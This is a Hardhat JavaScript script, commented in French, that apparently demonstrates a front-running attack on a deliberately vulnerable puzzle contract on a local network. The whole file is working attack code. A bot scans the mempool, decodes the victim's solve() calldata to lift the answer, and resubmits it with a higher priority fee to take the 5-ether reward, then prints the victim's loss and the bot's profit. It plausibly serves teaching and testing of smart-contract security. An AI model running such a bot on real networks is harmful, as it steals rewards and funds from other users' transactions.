// Attaque front-running sur PuzzleVulnerable, en local uniquement
// Lancer : npx hardhat run scripts/attack-puzzle.js
const { ethers } = require("hardhat");
const m = require("./utils/mempool");

// Le bot ne reçoit que son compte et le contrat public à surveiller.
// Tout ce qu'il sait de la victime vient du mempool.
async function runBot(bot, puzzle) {
  const target = (await puzzle.getAddress()).toLowerCase();
  const solutionHash = await puzzle.solutionHash();

  for (const tx of await m.readMempool()) {
    // 1. Garder les transactions des autres, envoyées au puzzle
    if (tx.to?.toLowerCase() !== target) continue;
    if (tx.from.toLowerCase() === bot.address.toLowerCase()) continue;

    // 2. Décoder le calldata pour lire la solution
    const call = puzzle.interface.parseTransaction({ data: tx.input });
    if (call?.name !== "solve") continue;
    const solution = call.args[0];
    console.log(`\n[BOT] solve() détecté, solution lue dans le calldata : "${solution}"`);

    // 3. Vérifier la solution avant de payer du gas
    if (ethers.id(solution) !== solutionHash) continue;

    // 4. Envoyer la même solution avec une priorité plus élevée
    const extra = ethers.parseUnits("5", "gwei");
    const priority = m.getPriority(tx) + extra;
    console.log(`[BOT] Copie envoyée avec une priorité de ${m.gwei(priority)}`);
    return puzzle.connect(bot).solve(solution, {
      maxPriorityFeePerGas: priority,
      maxFeePerGas: m.getMaxFee(tx) + extra,
      gasLimit: 150000,
    });
  }
  throw new Error("Le bot n'a trouvé aucune solution valide dans le mempool");
}

async function main() {
  await m.checkLocalNetwork();
  const [, victim, bot] = await ethers.getSigners();
  const names = {
    [victim.address.toLowerCase()]: "VICTIME",
    [bot.address.toLowerCase()]: "BOT",
  };

  // Préparation : seul le hash de la solution est stocké dans le contrat
  const solution = "le-mempool-est-public-7f3a9c";
  const reward = ethers.parseEther("5");
  const puzzle = await ethers.deployContract("PuzzleVulnerable", [ethers.id(solution)], {
    value: reward,
  });
  console.log("=== ATTAQUE FRONT-RUNNING : PUZZLE ===");
  console.log(`Récompense : ${m.ether(reward)}`);

  const victimBefore = await ethers.provider.getBalance(victim);
  const botBefore = await ethers.provider.getBalance(bot);

  await m.stopMining();
  try {
    // La victime a trouvé la solution et l'envoie
    const victimTx = await puzzle.connect(victim).solve(solution, {
      maxPriorityFeePerGas: ethers.parseUnits("2", "gwei"),
      maxFeePerGas: ethers.parseUnits("100", "gwei"),
      gasLimit: 150000,
    });
    await m.printMempool(puzzle, names);

    const botTx = await runBot(bot, puzzle);
    await m.printMempool(puzzle, names);

    await m.mineBlock();
    await m.printBlock(puzzle, names);

    // Résultats, calculés avec les soldes réels
    const victimAfter = await ethers.provider.getBalance(victim);
    const botAfter = await ethers.provider.getBalance(bot);
    const victimGas = await m.getGasCost(victimTx.hash);
    const botGas = await m.getGasCost(botTx.hash);

    console.log("\n--- Soldes avant / après ---");
    console.log(`VICTIME : ${m.ether(victimBefore)} / ${m.ether(victimAfter)}`);
    console.log(`BOT     : ${m.ether(botBefore)} / ${m.ether(botAfter)}`);

    console.log("\n--- Résultat ---");
    console.log(`Gagnant enregistré : ${names[(await puzzle.winner()).toLowerCase()]}`);
    console.log(`Victime, récompense attendue sans attaque : ${m.ether(reward)}`);
    console.log(`Victime, récompense manquée               : ${m.ether(reward)}`);
    console.log(`Victime, gas payé pour rien               : ${m.ether(victimGas)}`);
    console.log(`Bot, gas payé                             : ${m.ether(botGas)}`);
    console.log(`Bot, profit net (gas compris)             : ${m.ether(botAfter - botBefore)}`);

    if ((await puzzle.winner()) !== bot.address) throw new Error("L'attaque a échoué");
  } finally {
    await m.restoreMining();
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
